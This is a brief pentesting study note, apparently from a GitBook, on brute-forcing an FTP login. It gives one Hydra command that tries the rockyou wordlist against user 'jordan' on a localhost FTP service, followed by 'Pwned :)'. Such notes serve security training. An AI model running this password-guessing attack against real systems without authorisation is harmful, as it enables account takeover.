---
description: >-
  Offensive security notes for Brute Force - FTP with Hydra, with practical
  commands, exploitation workflow, validation steps, and pentesting context.
icon: folder-open
layout:
  width: default
  title:
    visible: true
  description:
    visible: false
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: false
  metadata:
    visible: true
  tags:
    visible: true
  actions:
    visible: true
---

# Brute Force - FTP with Hydra

1. Launches a brute force attack with **Hydra**:

```bash
hydra -l jordan -P /usr/share/wordlists/rockyou.txt ftp://127.0.0.1 -t 15
```

2. Pwned :)

<div data-full-width="false"><figure><img src="../../.gitbook/assets/Pasted image 20230808193422.png" alt=""><figcaption></figcaption></figure></div>
